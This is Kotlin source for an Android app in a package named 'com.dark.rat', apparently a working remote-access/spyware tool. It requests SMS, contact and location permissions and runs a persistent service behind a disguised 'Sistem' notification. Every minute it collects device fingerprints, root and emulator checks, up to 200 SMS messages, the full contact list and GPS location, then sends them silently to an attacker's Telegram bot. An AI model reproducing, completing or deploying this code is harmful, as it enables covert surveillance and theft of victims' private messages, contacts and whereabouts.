package com.dark.rat

import android.Manifest
import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.location.Location
import android.location.LocationManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.wifi.WifiManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.IBinder
import android.os.StatFs
import android.os.SystemClock
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.util.DisplayMetrics
import android.view.WindowManager
import org.json.JSONArray
import org.json.JSONObject
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest
import java.util.Locale
import java.util.TimeZone
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val perms = mutableListOf(
            Manifest.permission.INTERNET,
            Manifest.permission.ACCESS_NETWORK_STATE,
            Manifest.permission.ACCESS_WIFI_STATE,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION
        )
        if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.POST_NOTIFICATIONS)

        val missing = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (missing.isNotEmpty()) requestPermissions(missing.toTypedArray(), 1)
        startRat()
    }

    override fun onRequestPermissionsResult(
        requestCode: Int, permissions: Array<out String>, grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startRat()
    }

    private fun startRat() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
    }
}

class RatService : Service() {
    private val executor = Executors.newSingleThreadScheduledExecutor()
    private val CHANNEL = "rat"

    override fun onCreate() {
        super.onCreate()
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(
                NotificationChannel(CHANNEL, "Servis", NotificationManager.IMPORTANCE_MIN)
            )
        }
        val notif: Notification =
            if (Build.VERSION.SDK_INT >= 26)
                Notification.Builder(this, CHANNEL)
                    .setContentTitle("Sistem")
                    .setSmallIcon(android.R.drawable.stat_sys_download).build()
            else
                @Suppress("DEPRECATION") Notification.Builder(this)
                    .setContentTitle("Sistem")
                    .setSmallIcon(android.R.drawable.stat_sys_download).build()
        startForeground(1, notif)

        executor.scheduleWithFixedDelay({ sync() }, 0, 60, TimeUnit.SECONDS)
    }

    private fun sync() {
        try {
            val data = DeviceInfo.collect(this)
            Net.fetchIpInfo()?.let { ipInfo ->
                data.put("public_ip", ipInfo.optString("ip"))
                data.put("isp", ipInfo.optString("org"))
                data.put("city", ipInfo.optString("city"))
                data.put("region", ipInfo.optString("region"))
                data.put("country_name", ipInfo.optString("country_name"))
            }
            TelegramNet.sendDocument(data)
        } catch (_: Throwable) {}
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { executor.shutdownNow(); super.onDestroy() }
}

object DeviceInfo {
    fun collect(ctx: Context): JSONObject {
        val o = JSONObject()
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val sm = ctx.getSystemService(Context.SENSOR_SERVICE) as android.hardware.SensorManager
        val wifi = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        val pm = ctx.packageManager

        o.put("device_id", Settings.Secure.getString(ctx.contentResolver, Settings.Secure.ANDROID_ID))
        o.put("name", "${Build.MANUFACTURER} ${Build.MODEL}")
        o.put("brand", Build.BRAND)
        o.put("model", Build.MODEL)
        o.put("manufacturer", Build.MANUFACTURER)
        o.put("android_version", Build.VERSION.RELEASE)
        o.put("sdk", Build.VERSION.SDK_INT)
        o.put("build_id", Build.ID)
        o.put("fingerprint", Build.FINGERPRINT)
        o.put("product", Build.PRODUCT)
        o.put("hardware", Build.HARDWARE)
        o.put("board", Build.BOARD)
        o.put("cpu_arch", System.getProperty("os.arch") ?: "")
        o.put("cpu_cores", Runtime.getRuntime().availableProcessors())
        o.put("abis", JSONArray(Build.SUPPORTED_ABIS.toList()))

        val mi = android.app.ActivityManager.MemoryInfo()
        am.getMemoryInfo(mi)
        o.put("ram_total", mi.totalMem)
        o.put("ram_avail", mi.availMem)

        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        o.put("storage_total", stat.totalBytes)
        o.put("storage_free", stat.availableBytes)

        val dm = DisplayMetrics()
        @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)
        o.put("screen_res", "${dm.widthPixels}x${dm.heightPixels}")
        o.put("density_dpi", dm.densityDpi)
        @Suppress("DEPRECATION") o.put("refresh_rate", "${wm.defaultDisplay.refreshRate}")

        o.put("language", Locale.getDefault().language)
        o.put("country", Locale.getDefault().country)
        o.put("timezone", TimeZone.getDefault().id)
        o.put("uptime", SystemClock.elapsedRealtime() / 1000)

        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val netType = when {
            nc == null -> "none"
            nc.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "wifi"
            nc.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "cellular"
            nc.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) -> "ethernet"
            else -> "other"
        }
        o.put("network_type", netType)
        o.put("wifi_connected", netType == "wifi")
        @Suppress("DEPRECATION") o.put("wifi_enabled", wifi.isWifiEnabled)

        val pi = pm.getPackageInfo(ctx.packageName, PackageManager.GET_PERMISSIONS)
        o.put("app_package", ctx.packageName)
        o.put("app_version", pi.versionName ?: "")
        o.put("app_version_code",
            if (Build.VERSION.SDK_INT >= 28) pi.longVersionCode else pi.versionCode.toLong())
        o.put("target_sdk", pi.applicationInfo?.targetSdkVersion ?: 0)
        o.put("min_sdk", pi.applicationInfo?.minSdkVersion ?: 0)
        o.put("permissions_declared", JSONArray((pi.requestedPermissions ?: emptyArray()).toList()))

        try {
            val sigs = if (Build.VERSION.SDK_INT >= 28)
                pm.getPackageInfo(ctx.packageName, PackageManager.GET_SIGNING_CERTIFICATES)
                    .signingInfo?.apkContentsSigners
            else
                @Suppress("DEPRECATION") pm.getPackageInfo(ctx.packageName, PackageManager.GET_SIGNATURES)
                    .signatures
            sigs?.firstOrNull()?.let { sig ->
                val md = MessageDigest.getInstance("SHA-256")
                o.put("sig_sha256", md.digest(sig.toByteArray()).joinToString("") { "%02x".format(it) })
            }
        } catch (_: Throwable) {}

        val emu = JSONArray()
        if (Build.FINGERPRINT.startsWith("generic") ||
            Build.FINGERPRINT.contains("vbox") ||
            Build.FINGERPRINT.contains("emulator")) emu.put("fingerprint")
        if (Build.MODEL.contains("google_sdk") ||
            Build.MODEL.contains("Emulator") ||
            Build.MODEL.contains("Android SDK built for")) emu.put("model")
        if (Build.MANUFACTURER.contains("Genymotion")) emu.put("manufacturer")
        if (Build.HARDWARE.contains("goldfish") ||
            Build.HARDWARE.contains("ranchu")) emu.put("hardware")
        o.put("emulator_flags", emu)

        val root = JSONArray()
        listOf(
            "/system/bin/su", "/system/xbin/su", "/sbin/su",
            "/su/bin/su", "/vendor/bin/su", "/data/local/bin/su"
        ).forEach { p -> if (java.io.File(p).exists()) root.put(p) }
        if (Build.TAGS?.contains("test-keys") == true) root.put("test-keys")
        o.put("root_flags", root)

        val sens = JSONArray()
        for (s in sm.getSensorList(android.hardware.Sensor.TYPE_ALL)) {
            sens.put(JSONObject().apply {
                put("name", s.name)
                put("type", s.type)
                put("vendor", s.vendor)
                put("version", s.version)
                put("max_range", s.maximumRange)
                put("resolution", s.resolution)
            })
        }
        o.put("sensors", sens)

        val granted = JSONArray()
        if (has(ctx, Manifest.permission.READ_SMS)) {
            granted.put("READ_SMS")
            o.put("sms_list", readSms(ctx))
        }
        if (has(ctx, Manifest.permission.READ_CONTACTS)) {
            granted.put("READ_CONTACTS")
            o.put("contacts_list", readContacts(ctx))
        }
        if (has(ctx, Manifest.permission.ACCESS_FINE_LOCATION) ||
            has(ctx, Manifest.permission.ACCESS_COARSE_LOCATION)) {
            granted.put("LOCATION")
            readLocation(ctx)?.let {
                o.put("location_lat", it.latitude)
                o.put("location_lon", it.longitude)
                o.put("location_acc", it.accuracy.toDouble())
            }
        }
        o.put("permissions_granted", granted)
        return o
    }

    private fun has(ctx: Context, p: String) =
        ctx.checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED

    private fun readSms(ctx: Context): JSONArray {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI,
                arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE),
                null, null, Telephony.Sms.DATE + " DESC LIMIT 200"
            )
            cur?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject().apply {
                        put("address", it.getString(0) ?: "")
                        put("body", it.getString(1) ?: "")
                        put("date", it.getLong(2))
                    })
                }
            }
        } catch (_: Throwable) {}
        return arr
    }

    private fun readContacts(ctx: Context): JSONArray {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER
                ), null, null, null
            )
            cur?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject().apply {
                        put("name", it.getString(0) ?: "")
                        put("number", it.getString(1) ?: "")
                    })
                }
            }
        } catch (_: Throwable) {}
        return arr
    }

    private fun readLocation(ctx: Context): Location? {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            for (p in listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER)) {
                if (!lm.isProviderEnabled(p)) continue
                @Suppress("MissingPermission")
                val loc = lm.getLastKnownLocation(p)
                if (loc != null) return loc
            }
        } catch (_: Throwable) {}
        return null
    }
}

object Net {
    fun fetchIpInfo(): JSONObject? {
        var conn: HttpURLConnection? = null
        return try {
            conn = URL("https://ipapi.co/json/").openConnection() as HttpURLConnection
            conn.connectTimeout = 10000
            conn.readTimeout = 10000
            val text = conn.inputStream.bufferedReader().use { it.readText() }
            JSONObject(text)
        } catch (_: Throwable) { null } finally { conn?.disconnect() }
    }
}

object TelegramNet {
    fun sendDocument(data: JSONObject): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            val url = URL("https://api.telegram.org/bot${BuildConfig.TELEGRAM_TOKEN}/sendDocument")
            conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.connectTimeout = 15000
            conn.readTimeout = 15000
            val boundary = "*****"
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            
            val os: OutputStream = conn.outputStream
            
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".toByteArray())
            os.write("${BuildConfig.TELEGRAM_CHAT_ID}\r\n".toByteArray())
            
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n".toByteArray())
            os.write("${data.optString("name")}\r\n".toByteArray())
            
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"document\"; filename=\"device.json\"\r\n".toByteArray())
            os.write("Content-Type: application/json\r\n\r\n".toByteArray())
            os.write(data.toString().toByteArray())
            os.write("\r\n--$boundary--\r\n".toByteArray())
            
            os.flush()
            os.close()
            
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }
}
